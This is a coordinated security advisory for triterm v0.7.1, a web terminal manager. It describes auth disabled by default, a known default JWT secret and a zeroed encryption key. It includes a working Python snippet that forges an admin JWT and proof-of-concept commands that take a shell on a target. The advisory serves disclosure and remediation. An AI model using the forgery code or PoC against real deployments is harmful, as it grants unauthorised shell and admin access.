# CVE — vasandkumar/triterm Auth Disabled by Default + JWT Forgery

**Severity:** Critical (CVSS 3.1: 10.0)
**Affected version:** triterm v0.7.1
**Reporter:** Mateus Gama (theblessone.sec@gmail.com)
**Disclosure:** Coordinated — 2026-05-27 (issue #20)

---

## Summary

Triterm is a web-based terminal manager with claimed RBAC and multi-user support.
Despite having proper authentication code, it ships with **all security disabled by default**
and predictable cryptographic secrets.

| # | Finding | CVSS |
|---|---|---|
| 01 | `REQUIRE_AUTH=false` by default → unauthenticated PTY shell for anyone | **10.0** |
| 02 | `JWT_SECRET=your-secret-key-change-in-production` → admin token forgery | 9.1 |
| 03 | `ENCRYPTION_KEY=000...0` (64 zeros) → OAuth tokens decryptable | 8.1 |

---

## FINDING-01 — Auth Disabled by Default

`.env.example` ships with `REQUIRE_AUTH=false`. The Socket.IO middleware allows any
unauthenticated client to connect. The `create-terminal` handler spawns a PTY for any
socket, authenticated or not:

```typescript
// index.ts — REQUIRE_AUTH=false by default
const requireAuth = process.env.REQUIRE_AUTH === 'true';  // false

if (!token) {
  if (requireAuth) return next(new Error('Authentication token required'));
  next();  // ← unauthenticated client proceeds
}

// create-terminal handler
socket.on('create-terminal', async (data, callback) => {
  const userId = socket.data.user?.userId;  // undefined for anon
  const term = pty.spawn(shell, [], { env: process.env }); // PTY for anyone
});
```

## FINDING-02 — JWT_SECRET Forgery

Even with `REQUIRE_AUTH=true`, a default deployment uses the public secret, allowing
admin token forgery:

```python
import jwt
token = jwt.encode(
    {"userId": "any", "role": "ADMIN", "email": "x@x.com", "username": "x",
     "exp": 9999999999},
    "your-secret-key-change-in-production",  # publicly known default
    algorithm="HS256"
)
```

---

## Proof of Concept

```bash
# Default config attack — get shell without credentials
python3 poc/unauth_shell.py ws://target:3000

# JWT forgery attack — forge admin token
python3 poc/forge_jwt.py http://target:3000
```

---

## Remediation

1. Change `.env.example` defaults:
   - `REQUIRE_AUTH=true`
   - `HOST=127.0.0.1`
   - `JWT_SECRET=` *(empty — force user to generate)*
   - `ENCRYPTION_KEY=` *(empty — force user to generate)*
2. Refuse to start if secrets are missing or use the default values
